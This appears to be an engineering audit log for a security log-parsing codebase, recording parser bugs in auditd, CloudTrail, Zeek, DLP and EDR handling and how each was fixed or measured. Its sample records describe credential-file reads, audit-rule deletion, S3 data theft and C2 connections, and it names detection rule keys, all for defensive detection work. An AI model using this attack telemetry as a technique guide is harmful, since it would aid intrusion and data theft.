### [linux-unix] ~~auditd `user` is a raw numeric UID, and the 4294967295 UNSET sentinel is stored as a literal username~~  **[FIXED]**

- **Impact:** server/logParsers.ts:1188 — `user: safeUser(fields.acct || fields.uid || fields.auid)`. safeUser's _USER_PLACEHOLDER list (line 233) covers "-", "n/a", "unknown", "?" but NOT 4294967295, so the sentinel passes straight through. Two consequences: (1) every auditd SYSCALL / USER_CMD / ADD_USER / SERVICE_STOP record identifies the actor as "0" or "1000" rather than root/alice, so `user=root` rules, user pivots, watchlist matches and UEBA entity resolution never join auditd process telemetry to the same account seen in auth.log (which correctly yields user="root"); (2) a phantom user entity literally named "4294967295" is created and baselined — and it appears on exactly the records that matter, e.g. this `op=remove_rule` CONFIG_CHANGE, which is audit-rule deletion (anti-forensics, T1562.006) performed by a non-login process. That is the auditd equivalent of the "N/A user" bug the safeUser docblock was written to prevent.
- **Observed:** `### config_change-rule-removed :: {"p":"auditd","cat":"audit","lvl":"info","user":"4294967295","action":"remove_rule:1"}
### syscall-exec-success  :: {"p":"auditd",...,"user":"0","action":"exec:/usr/bin/bash"}
### syscall-open-FAILED   :: {"p":"auditd",...,"user":"1000","action":"exec:/usr/bin/cat"}
### user_cmd-sudo         :: {"p":"auditd","cat":"audit",...,"user":"1000"}
### add_user           `

### [linux-unix] ~~auditd SYSCALL: success=no is indistinguishable from success=yes, the audit rule `key=` is dropped, and non-exec syscalls are mislabelled action="exec:..."~~  **[FIXED]**

- **Impact:** server/logParsers.ts:1172-1174 — `action = op ? ... : isExec && fields.exe ? \`exec:${fields.exe}\` : undefined`, where isExec is `/EXECVE|SYSCALL|PROCTITLE/`. Every SYSCALL record therefore gets action="exec:<exe>" regardless of which syscall fired, so a denied read of /etc/shadow is reported as a process execution of /usr/bin/cat. `success=` is never read, so the failure/success distinction is lost entirely and both level out at "info". Most costly is the dropped `key=`: the audit-rule key is the name of the detection the site deliberately armed (CIS-benchmark and Neo23x0 auditd rulesets are keyed — 'shadow_access', 'privileged_exec', 'T1053_cron', ...) and is the canonical field auditd content is written against. With no key, no success and a fabricated exec action, the auditd file-watch and privileged-command rulesets have nothing to key on and quietly return zero results.
- **Observed:** `### syscall-open-FAILED  :: {"p":"auditd","cat":"process","lvl":"info","user":"1000","action":"exec:/usr/bin/cat"}
### syscall-exec-success :: {"p":"auditd","cat":"process","lvl":"info","user":"0","action":"exec:/usr/bin/bash"}

No fields at all on either — no key, no success/outcome, no comm, no syscall number.`

## LOW (1)

### [cloud-aws] ~~CloudTrail S3 data events drop bucketName and object key — parseAWSS3Json is structurally unreachable~~  **[FIXED]**

- **Impact:** S3 CloudTrail data events are the primary telemetry for cloud data exfiltration (T1530). With bucket and object key absent from every normalized field, no rule or hunt can scope to a sensitive bucket, no per-bucket threshold/aggregation is possible, and an analyst triaging "AWS Unauthorized API Call" (cloudDetectionRules cloud-aws-019, high, thresholded on AccessDenied) cannot see what was being reached for. The critical rule cloud-aws-005 "AWS S3 Bucket Made Public" fires without naming the bucket that was exposed.
- **Should be claimed by:** parseAWSS3Json (server/logParsers.ts:36488)
- **Observed:** `parser=cloudtrail source=s3.amazonaws.com level=info cat=cloud
    user="mallory" srcIp="192.0.2.60" action="GetObject" host="123456789012"
    msg="GetObject by arn:aws:iam::123456789012:user/mallory "

Neither "corp-secrets" nor "prod/dump.sql" nor the 100 MB bytesTransferredOut is present. Same on the denied variant and on the bucket-exposure event:
  GetObject + errorCode AccessDenied on corp-`

## Refuted

- edr: parseSophosCentral (line 4701, JSON dispatch #135) claims every Cortex XDR alert — wrong vendor, hostname replaced by endpoint_id, user/IP/command line all dropped — NOT REPRODUCED — the claim is stale, describing a defect already fixed in an ancestor commit of HEAD. Re-running the EXACT claime
- edr: SentinelOne threat JSON loses the endpoint hostname — parseSentinelOne reads agentDetectionInfo.agentComputerName but the v2.1 threats API puts it in agentRealtimeInfo — NOT REPRODUCED. Running the claim's exact raw line through parseLogLine yields hostname present: C1_s1_realtimeinfo_REAL -> {
- edr: Several EDR JSON parsers store a rawLine truncated to 500 chars, so the archived raw event is unrecoverable and the detection-field sweep runs on a chopped event — The 500-char truncation is REAL code and reproduces, but BOTH claimed impacts are disproven, and 4 of the 8 named parsers never fir
- privileged-access: parseVenafiJson hijacks every {EventType, Result} record — Delinea/Thycotic Secret Server credential access loses actor, source IP and secret name — NOT REPRODUCED. Running the claim's exact raw line through parseLogLine yields parserUsed":"parseDelineaJson" with source":"delinea-
- privileged-access: JumpCloud admin-side Directory Insights events fall through to the generic json parser — failed admin console login normalises identically to a success — NOT REPRODUCIBLE — already fixed at HEAD. I ran the exact claimed raw line and got the opposite of the reported output: J1-exac
- privileged-access: CyberArk audit JSON that names the acting principal 'Issuer' reaches no CyberArk parser — user, sourceIp and action all dropped — Reproduced the literal behavior but the finding is void on realism and its causal story is falsified.

WHAT REPRODUCES: The claim's exact lines do fall
- privileged-access: parseJumpCloud's service allow-list omits password_manager, dropping vault item-read events to the generic parser — Not reproducible — the claim describes code that does not exist in this repo. It cites logParsers.ts:52079 with allow-list [\"directory\",\"sso\",\"radius\",\"ldap\"
- database: Oracle .aud audit block is shredded by the line-splitting ingest: the statement is divorced from the DB user, client IP and status — Mechanics reproduce, but the claim's load-bearing impact assertion is false and it targets dead code.

1) REPRODUCED (surface only): parseLogFile() (server/l
- mail-dlp: Cisco ESA / IronPort AsyncOS mail_logs: the log's own timestamp is discarded and replaced with ingest time — Behavior reproduces literally but the defect is inert. Probe (run 2026-08-01T21:39:19.582Z) confirmed parseLogLine returns ts=2026-08-01T21:39:19.600Z for "Wed Jul 30 21:18:40 2026 
- cloud-aws: GuardDuty finding `type` is never emitted into any normalized field — two out-of-box GuardDuty rules are permanently inert — The parser BEHAVIOR reproduces, but the claimed DETECTION IMPACT is disproven by running the real matcher.

REPRODUCED: parseGuardDuty (server/logParsers.ts:4129) c
- saas-collab: Google Drive external ACL grant is claimed by parseGoogleWorkspace; parseGoogleDrive is unreachable and the shared doc, the visibility change and the external recipient are dropped — Reproduced the exact output, but the claim's causal thesis and its "expected" are both refuted by execut

---

## Post-audit round — over-broad gates on universal field names (2026-08-03)

The 58 findings above are all fixed. This section records what the NEXT sweep
found, and one structural question closed with a measurement rather than an
opinion.

### [attribution] ~~Seventeen parser gates rested on a bare truthiness test on a universally-named field~~  **[FIXED]**

- **Impact:** A gate of the form `if (!obj.policy_name && !obj.x) return null;`
  reduces to "claim any JSON that carries policy_name". Two were reachable and
  provably wrong: a real **Microsoft Defender for Cloud Apps** mass-download alert
  (`{policy_name:"Mass download by a single user", app_id, appName, alertType,
  user, severity}`) was labelled **Trellix DLP** with MCAS's own fields dropped,
  and a real **Trellix DLP** incident (`{event_type:"dlp_incident", source_user,
  file_name, content_type, destination_type}`) was labelled **Symantec DLP**,
  emitting `[SymantecDLP] policy=… incident= user=`. Fifteen more were latent
  behind the JSON short-circuit: `itemName` (Akeyless), `alert_id` (Arbor,
  Digital Shadows, Orca), `requestId` (AWS API Gateway), `policy_name`
  (BeyondTrust EPM, Defender for Cloud Apps, PingIdentity), `session_id`
  (Centrify, Exabeam, HashiCorp Boundary), `policyName` (CyberArk EPM), and
  `rule` (Falco audit, Falco B210, Sysdig Falco workload).
- **Fixed by:** each universally-named key now requires a product-specific
  companion field. Invariant **#686**, universe block **2y**.

### [structural] The JSON short-circuit shadows 800 parsers — MEASURED, and deliberately NOT changed

- **Finding:** `parseJSON` runs hundreds of vendor-specific branches and then ends
  in an unconditional generic fallback that returns a value for any valid JSON,
  so dispatch step 1 short-circuits every `{`-leading line. **800 parsers**
  dispatched further down `parseLogLineInternal` take a string and `JSON.parse`
  it internally, making all 800 dead code for the only input shape they can
  receive. Confirmed with realistic vendor records for CyberArk PTA, Centrify
  Privilege Service, Akeyless Vault, HashiCorp Boundary and Digital Shadows —
  every one reached the generic fallback.
- **The fix was built and measured, then reverted.** Deferring the generic result
  so the rest of the chain gets its turn: routing over the 2,767-line corpus was
  **byte-identical**, the 8,332-input adversarial battery showed 0 throws, and the
  cost fell only on unrecognised JSON (the corpus path was unaffected). But on
  the five realistic records, **all five came out WORSE than the generic
  normalizer**: Centrify and Boundary lost the user entirely and emitted an
  all-empty message; Akeyless, CyberArk PTA and Digital Shadows replaced a clean
  summary with the raw JSON blob. The shadowed parsers are low-quality stubs that
  read fields the real records do not have.
- **Conclusion:** the shadowing is real, but rerouting into it would be a
  regression dressed as a fix. The remedy is to raise those parsers' extraction
  quality first, then reroute. Recorded at the dispatch site so it is not
  re-litigated from intuition. **Open.**

### [quality] ~~~853 parsers share `message: obj.message || obj.msg || obj.description || ""`~~  **[FIXED]**

- Any of them that claims a record without one of those three top-level keys
  emits an **empty message**. Confirmed three times independently this session
  (`parseNetflowB169Json`, `parseTraceeB167Json`, `parseVeeamExtJson`), each fixed
  as a one-off. **Fixed systemically:** a shared `_msgOrSummary` helper renders the
  record's own most informative scalar fields when the conventional keys are
  absent, applied to all 853 sites. Measured 262 of 2,767 corpus lines (9.5%)
  claimed with a blank message before, **0 after**. Invariant **#687**, universe
  block **2z**.

### [ordering] ~~`*Syslog` parsers claim `{`-leading JSON documents~~  **[FIXED]**

- `parseAkeylessVaultSyslog`, `parseCentrifyPrivilegeSyslog` and
  `parseDigitalShadowsSyslog` each claimed a JSON record ahead of their own
  `*Json` sibling, emitting the raw blob as the message. The class is wider than
  those three: a text parser's gate is usually a vendor-name substring, which the
  vendor's own JSON satisfies just as well as its syslog.
- **Fixed:** a shared `_isJsonDoc` guard, applied to all **1,936** parsers that
  take a raw line and never parse JSON themselves. `{` only — `[` is not a usable
  marker, and guarding on it sent ten corpus lines (Apache error, ModSecurity,
  Envoy access, Elasticsearch, WebSphere) to the raw fallback. Invariant **#689**,
  universe block **3a**.

### [attribution] ~~The distinctiveness detector, third attempt — and the two live mis-attributions it found~~  **[FIXED]**

- Two hand-built detectors failed first. A curated "universal field names" word
  list missed `risk_score`, and every word it missed turned out to be a live bug.
  A name-token-overlap heuristic returned **293 candidates, mostly false** —
  `aws_kms_audit_event`, `xrayTrace` and `webaclId` are distinctive but share no
  token with the parser's name.
- **What works is asking the file itself:** count how many DIFFERENT parsers read
  a key. A key only its own parser reads is distinctive; one 30 parsers read is
  not, and gating on it alone means "claim any JSON that carries it". `severity`
  is read by 1,324 parsers, `src_ip` by 1,239, `event_type` by 66, `risk_score`
  by 32 — while `schemaVersion`, `detectorId`, `mandiant_id` and `threat_rating`
  are read by exactly 1.
- **The model matters as much as the measure.** Reading only a parser's FIRST
  guard over-reports badly (42 flagged, including GuardDuty and Mandiant, whose
  own markers are read by 1 parser each). A parser's guards are a CONJUNCTION, so
  it is over-broad only when NO guard is a distinctive requirement — and a guard
  is distinctive only when EVERY one of its OR'd alternatives is. That model gave
  **12**, all genuine.
- **Two were live mis-attributions that every previous sweep missed:** a Zeek
  `conn` record claimed by `parseSuricataEVE` on `{event_type, proto}` and
  emitted as `"connection: undefined → undefined"`, and a Tenable vulnerability
  finding claimed by `parseGitLabSecurityJson` on a bare string `scanner`. Nine
  more were latent (Nozomi, Armis, ntopng, ScoutSuite, Nexpose, BeyondTrust,
  Asimily, Tracee-B285, Graylog). All eleven fixed; Suricata now requires
  membership in EVE's closed `event_type` vocabulary as a HARD requirement.
- **The measure is now a ratchet.** `parser-universe` block 3b recomputes it from
  the source on every run, so the class cannot regrow. Invariant **#691**.

### [structural] ~~The JSON short-circuit makes 800 parsers dead code~~  **[FIXED]**

- `parseJSON` ends in an unconditional generic fallback, so dispatch step 1
  short-circuited every `{`-leading line — and 800 parsers dispatched further
  down `parseLogLineInternal` take a string and `JSON.parse` it internally,
  making all 800 dead code for the only input shape they can ever receive.
- **It took three attempts, and the first two were right to be rejected.**
  1. Rerouting alone made all five test records WORSE, because TEXT parsers —
     whose gates are vendor-name substrings — intercepted the JSON ahead of the
     `*Json` parser written for it. Fixed by `_isJsonDoc` on 1,936 parsers.
  2. With that guard, four of five improved but one mis-attributed, because gates
     resting on a widely-read key became reachable. Fixed by measuring
     distinctiveness as cross-parser key frequency, now a ratchet.
- **Shipped with both in place.** 15 of 15 hand-written realistic vendor records
  now reach their own parser (CyberArk PTA, Centrify, Akeyless, HashiCorp
  Boundary, Digital Shadows, AWS KMS, IAM Access Analyzer, AppOmni, Adaptive
  Shield, Orca, Nozomi, Armis, API Gateway, Beyond Identity, Azure PIM), where 10
  of them previously reached only the generic normalizer. Corpus routing is
  byte-identical, the adversarial battery is clean, and throughput is unchanged.
  Coverage 2,379 → **2,389**; the 15 records are corpus fixtures, so reverting the
  fix degrades them rather than silently un-fixing the class. Invariant **#693**.
- **One interaction the reroute exposed, caught by an existing invariant:** the
  text chain's 3-gram prefilter had no `\u`-escape guard. That was correct while
  the chain only saw text — a text gate matches the same raw bytes the index is
  built from — but a JSON document's `*Json` gates read the PARSED object, where
  `"event\u004Eame"` is present though the raw-text index never saw it. The
  guarded index is now used for JSON documents and the cheap one for text.

### [levels] ~~Fifteen parsers mapped `critical` to the illegal level `"critical"`~~  **[FIXED]**

- Only `error`/`warn`/`info`/`debug` are legal. Fifteen severity maps contained
  `critical: "critical"`, so the **highest-severity record each of those sources
  emits** — the CRITICAL alerts specifically, not the routine ones — was stored
  with a level nothing downstream can rank, filter or alert on.
- Found by writing a realistic Dragos OT threat-alert fixture for a
  previously-unexercised parser: the universe suite's "every claimed result is a
  legal event" check failed on it immediately. Invariant **#694**.

### [attribution] ~~DLP, CASB and compliance records claimed by Kubernetes tooling~~  **[FIXED]**

- Three more live mis-attributions, found the same way: a **Forcepoint DLP**
  incident and a **McAfee MVISION CASB** share were both claimed by
  `parseKyvernoJson` — a Kubernetes admission controller — and rendered as
  `[Kyverno] policy=… rule= action=`; a **Drata SOC 2** control failure was
  claimed by `parseKubescape` on a bare `framework` and rendered as
  `Kubescape: [MEDIUM]  —  []`; and a **Microsoft Purview DLP** block was claimed
  by `parseSysdigSecureCNAPPJson` on a bare `ruleName`. Each now requires its own
  product context.
- **A limit of the frequency measure, worth recording:** `framework` is read by
  only 6 parsers in this file, so the distinctiveness ratchet scored it as
  distinctive — but Drata, Vanta and Secureframe all emit it. **Rarity in this
  file is not distinctiveness in the world.** The ratchet catches the common case;
  realistic records for unexercised parsers catch this one.

### [coverage] ~234 parsers gate only on markers that appear in no sample data — **open**

- Measured: 234 parsers' entire entry gate consists of markers that (a) only that
  parser reads and (b) appear nowhere in the 18-file corpus. **Some are legitimate
  and simply uncovered** — `parseAWSSecretsManagerJson` gates on the real
  CloudTrail eventSource `secretsmanager.amazonaws.com`. **Others read as
  synthesised**: `kerberos_audit_extended`, `saml_audit_extended`,
  `oidc_token_audit`, `purviewDlpRule`, `product === "ForcepointDLPCloud"`,
  `simian_army`, `netflix_chaos`, `binaryedge_event_id`. A parser gated on a tag
  no product emits can only fire if a shipper adds it by hand.
- Not actioned: separating the two requires per-vendor knowledge, and deleting or
  regating 234 parsers on a heuristic would be worse than leaving them. Recorded
  so the parser count is read with this caveat. **Open.**

### [payload] ~~The field a detection rule matches on was dropped from the event~~  **[FIXED]**

- Found the same way as the last round — realistic records for parsers the corpus
  never exercised.
- **Zeek/Corelight dropped every log type's payload.** An `ssl` record came out as
  `[ssl] 10.4.2.15 -> 45.77.12.9 proto=`, losing the **JA3 hash** (the TLS client
  fingerprint malware families are tracked by), the **SNI** (`evil.test` — the C2
  domain the connection actually asked for) and **validation_status**
  (`self signed certificate`, the classic C2 indicator). `dns` lost the query,
  `http` the host and URI, `files` the hash and filename. All now surfaced.
- **McAfee MVISION CASB reduced an external share to one word.** The message was
  `obj.action || obj.policy_name || obj.threat_name` — so an external share of
  `Q3-Forecast.xlsx` to `outside@evil.test` was stored as `"blocked"`, with the
  app, the file, the recipient, the policy and the actor all dropped.
- **An Ivanti Neurons MDM jailbreak detection was filed as IBM MaaS360**, because
  `complianceState` is generic MDM vocabulary that Ivanti, Intune, Workspace ONE
  and Jamf all emit. MaaS360 now needs a MaaS360 wrapper alongside it; a real
  MaaS360 record still lands, asserted in both directions.
- **HashiCorp Vault stored the auth METHOD as the principal.** `auth.display_name`
  is literally `"token"` for token auth, so every token-authenticated Vault
  operation — including a root-policy read of `secret/data/prod/db-root` —
  collapsed onto one synthetic entity in UEBA and entity search.
- Invariant **#696**; 11 more records added as corpus fixtures.

### [attribution] ~~Endpoint and asset vocabulary attributed one vendor's record to another~~  **[FIXED]**

- Three more live mis-attributions, same instrument (realistic records for
  unexercised parsers), same class (a gate resting on vocabulary the whole
  industry shares):
  - **An Acronis Active Protection ransomware BLOCK** — 1,204 files encrypted by
    `enc.exe` — was filed as a **Tracee** syscall event, because `processName`
    alone satisfied Tracee's gate. Every EDR, EPP and container tool emits a
    process name. Tracee now needs the syscall or the pid alongside it.
  - **A Claroty unauthorized-PLC-configuration-change alert** was filed as
    **Datto**, an MSP backup product, because `siteName` + `alertType` satisfied
    its gate. Claroty, Nozomi and Armis all name a site and an alert type. Datto
    now requires its own asset namespace (`deviceName`).
  - **A Shodan Monitor exposure alert** (Elasticsearch open to the internet) was
    filed as **Elastic Security** and rendered as
    `Elastic Security  severity=critical host= user=` with every Elastic field
    empty, because `ruleName || severity` is every alerting product on the market.
- All three now carry corpus fixtures in **both directions** — the foreign record
  and the vendor's own — so a re-broadening degrades the suite rather than
  silently returning. Invariant **#697**.
- Also added: an invariant for the **inverse** of the text-parser JSON guard. A
  parser that both declines JSON documents and parses JSON internally is dead
  code for its only input shape. The 1,936-parser codemod excluded JSON parsers
  correctly (verified: 0), and it now stays that way in both directions.

### [quality] ~~The empty-message fix was per-expression, so variants survived~~  **[FIXED]**

- The ~850-parser fix routed one exact expression through `_msgOrSummary`.
  Variants — `obj.message || obj.msg || obj.description || obj.alert_type || ""`,
  `obj.rule_name || obj.alert_name || obj.message || ""` — were untouched, and
  **four surfaced the moment realistic records were written** for Authomize,
  Varonis, Sigstore/cosign and Push Security: each claimed its record and emitted
  a blank row.
- **Chasing expressions cannot close a class.** A post-parse backstop now rescues
  any claimed line with a blank message, whatever expression produced it, and it
  runs BEFORE the IOC sweep so a rescued message still yields its hashes, URLs
  and CVEs. Verified against the 2,812-line corpus plus shapes designed to defeat
  every message expression in the file: **0 blank**. Invariant **#698**.

### [process] ~~A release shipped with three version surfaces and no notes~~  **[FIXED]**

- The 2.790.0 docs step bumped VERSION, package.json and the README version line,
  then aborted on a **percent sign in the notes body** before writing the banner
  or the CHANGELOG entry — and its commit message named a different version
  again. Caught on the post-push check and repaired in a follow-up.
- New `tools/release-notes.mjs` makes it structurally impossible: notes come from
  FILES (no format strings, no interpolation — a body containing `%`, backticks
  or `${}` is just bytes), and every file is validated and rendered in memory
  before any of them is written, so a failure leaves the tree untouched.

### [instrument] ~~The coverage instrument did not scale — now it does~~  **[FIXED]**

- Hand-writing realistic records found a live defect every round, but at ~15 a
  round against **1,436 unexercised identities** it would take ~95 rounds.
- **New: emission-derived synthesis.** For every object parser, build a candidate
  from the fields it READS — gate and emission together — and ask whether dispatch
  routes it back to itself. Deriving from the EMISSION is the whole point: the
  five fixtures replaced this session were derived from entry GATES, which supply
  the minimum to pass the guard, so they encoded each guard's bug as a contract
  and failed the moment the guard was fixed.
- **First run, 1,916 candidates:** 1,303 routed to themselves, **330 were claimed
  by a different parser**, 283 fell to generic. It also independently validated
  both backstops shipped earlier — **0 blank messages, 0 illegal levels** across
  all 1,916.
- **Two live over-broad gates found and fixed:** `parseDuo`'s guard used
  `obj.event_type === undefined` as an escape, so ANY record merely carrying an
  event_type passed it — Rapid7 InsightIDR, Jamf and KnowBe4 records were all
  emitted as `"Duo blocked:  via "` with every Duo field empty. And
  `parseRSANetWitnessJson` accepted `rule_name` plus an address, which is every
  network security product — it claimed Palo Alto Panorama, Check Point Infinity,
  ntopng and Varonis records. After both: 313 cross-claims, 1,319 self-routing.
- **Now a ratchet** in `parser-universe` block 3d, and reproducible outside the
  test run via `tools/synth-emission-records.mjs`. Invariant **#699**.
- Caveat recorded: a synthesised record carries up to 24 keys, so some
  cross-claims are artifacts of the record looking like several products at once
  (the Kubernetes cluster of claims is this). The ratchet measures a trend, and
  each individual claim still needs a realistic record to confirm.
